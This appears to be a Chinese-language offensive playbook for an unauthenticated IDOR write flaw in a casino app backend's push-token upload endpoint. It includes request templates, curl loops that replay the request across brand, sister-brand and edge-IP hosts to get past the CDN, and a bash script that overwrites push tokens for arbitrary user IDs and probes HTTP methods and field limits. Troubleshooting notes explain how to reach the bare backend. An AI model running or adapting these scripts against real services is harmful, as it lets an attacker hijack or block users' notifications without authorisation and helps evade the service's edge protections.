# /api/sys/uploadFirebaseMsgToken —— 非预期写入 + 任意 userId（IDOR 写）

## 前置条件
1. 目标为博彩/泛娱乐 App 自研后端，接口形如 `/api/sys/uploadFirebaseMsgToken`，JSON 信封 `{"result":1,"info":null,"data":"Success","arrs":null,"success":true}`。
2. 该后端可经主站 API 子域、姊妹品牌域、或云边缘/Global Accelerator IP 直连到达；不强制 token/time/r 签名。
3. 接口路径与字段名可用 APK 反编译（DEX strings）或 H5 bundle 检索还原：`uploadFirebaseMsgToken` / `iosPushToken` / `firebaseMsgToken` / `deviceUid` / `gaid` / `bangVersion` / `channel`。
4. 无需账号、会话、Cookie、Authorization。

## 请求模板
```
POST /api/sys/uploadFirebaseMsgToken HTTP/2
Host: casino-api.<brand>.tld
Content-Type: application/json

{"country":"ug","deviceUid":"devA8864","platform":3,"iosPushToken":"tokUSER12345","userId":12345}
```
成功回显：
```
HTTP/2 200  content-length: 68
{"result":1,"info":null,"data":"Success","arrs":null,"success":true}
```

## 多入口重放（同一后端，任一命中即成立）
```bash
for H in casino-api.<brand>.tld casino-apic.<brand>.tld casino-api.<sister>.tld; do
  echo "== $H"
  curl -sk --noproxy '*' -H 'Content-Type: application/json' \
    -X POST https://$H/api/sys/uploadFirebaseMsgToken \
    -d '{"country":"ug","deviceUid":"devA8864","platform":3,"iosPushToken":"tokUSER12345","userId":12345}'
  echo
done
# 边缘 IP 旁路（保持 Host）
curl -sk --noproxy '*' -H 'Host: casino-api.<brand>.tld' -H 'Content-Type: application/json' \
  -X POST https://<EDGE_IP>/api/sys/uploadFirebaseMsgToken -d '{...}'
```

## 复现脚本
```bash
#!/usr/bin/env bash
# 用法: ./uploadFirebaseMsgToken_unauth_idor.sh <api-host> [edge_ip]
H="${1:?api host}"; IP="${2:-}"
RESOLVE=(); [ -n "$IP" ] && RESOLVE=(--resolve "$H:443:$IP")

post () {  # $1=userId  $2=pushToken  $3=deviceUid
  curl -sk --noproxy '*' "${RESOLVE[@]}" -H "Host: $H" -H 'Content-Type: application/json' \
    -X POST "https://$H/api/sys/uploadFirebaseMsgToken" -d "{
      \"country\":\"ug\",\"deviceUid\":\"$3\",\"platform\":3,
      \"iosPushToken\":\"$2\",\"userId\":$1}"
  echo
}

echo '[1] 基线（userId=12345）'
post 12345 tokUSER12345 devA8864

echo '[2] 任意 userId 覆盖（无归属校验，含 0/-1/极值/省略）'
for u in 0 1 -1 42 12345 777 999999999 2147483647; do post "$u" "tok_$u" "dev$u"; done

echo '[3] 业务分支探测：空 JSON 应为 result=103'
curl -sk --noproxy '*' "${RESOLVE[@]}" -H "Host: $H" -H 'Content-Type: application/json' \
  -X POST "https://$H/api/sys/uploadFirebaseMsgToken" -d '{}'; echo

echo '[4] 落库证明：256 应 Success，257 应 result=500'
T256=$(printf 'A%.0s' $(seq 1 256)); T257="${T256}A"
post 777 "$T256" dLen
post 777 "$T257" dLen
post 777 "" dLen    # 空串 -> 103

echo '[5] 覆盖语义：同 userId 连写不同 token'
for i in 1 2 3; do post 12345 "tokRw_$i" devA8864; done

echo '[6] 方法级：PUT/DELETE/PATCH 同体'
for M in PUT DELETE PATCH; do
  curl -sk --noproxy '*' "${RESOLVE[@]}" -H "Host: $H" -H 'Content-Type: application/json' \
    -X $M "https://$H/api/sys/uploadFirebaseMsgToken" \
    -d '{"deviceUid":"devA8864","iosPushToken":"tokM","userId":12345}'; echo
done
curl -sk --noproxy '*' -X OPTIONS -D- -o /dev/null "https://$H/api/sys/uploadFirebaseMsgToken"
```

## 判据
| 观察 | 结论 |
|---|---|
| 零签名头 + 200 `{"result":1,"data":"Success"}` | 接口无鉴权，成立 |
| userId 0/1/-1/12345/2147483647 或省略 全部 Success | 无归属校验，任意账号推送通道可被覆盖（IDOR 写） |
| 空 JSON `{}` → `result=103` | 存在真实参数校验分支，非静态假响应 |
| 256 字符 Success / 257 → `result=500`；空串 103 | 写入落到 VARCHAR(256) 真实列 |
| PUT/DELETE/PATCH 同体 Success；OPTIONS 列全方法 | 无方法级白名单 |
| 同 userId 连写不同 token 均 Success | 覆盖/抢占语义，无唯一约束 |
| 不存在路径 404/107；GET 500/107 | 排除「万径皆 200」 |

## 影响面（封顶）
把验证者控制（或任意自造）的 FCM/APNs token 绑定/覆盖到任意 userID：
- 抢占/覆盖真实设备的推送归属，真实用户可能收不到关键通知（DoiS 效果）；
- 若后端后续有推送行为，token 对应的攻击者设备可能收到本应发给该 userID 的消息。
匿名侧无法回读已写入 token、未找到匿名可调的推送触发端点，因此不宣称可任意推送内容；本条为「非预期写 + 归属可被抢占」。

## 阴性记录（勿反复试）
- `/api/sys/` 邻居接口、`/api/flutter/userTokenList` → 404/107
- `/api/center/user/getUserInfo|settingSwitch|casinoProperty|vip|userReport|popup` → 200/76 `403 Forbidden.`
- `/api/center/user/betToken` → 105
- `/api/center/notification/msg`、`/api/center/pushMessage/clickCallback` → 200/107（busy 信封）
- `/api/bet/auto/pushMessage` → 404/107

## 失败常见原因
- `result=103`：缺 deviceUid / iosPushToken，或字段名大小写不符（按 APK 原名精确写）。userId 非必填。
- `result=500` system busy：token 超 256 字符，被列长度拦截（不是接口坏了）。
- 403 / CloudFront 地域页 / 无响应：命中的是 CDN 边而不是裸后端；换 ELB/GA IP 直连 + `--resolve` 保持 Host，或用同品牌其它 API 子域。
- 网关统一 JSON 404 信封：路径写错（检查前缀 `/api/sys/`），或该版本已加签名中间件。
- 有系统代理的机器加 `--noproxy '*'`，否则代理可能改写 Content-Length/Host 导致判别失真。

## 证伪条件
257 字符 token 不再报错、出现按 userId 匿名回读 token 的接口、或 PUT/DELETE 返回非 Success → 修正对应结论。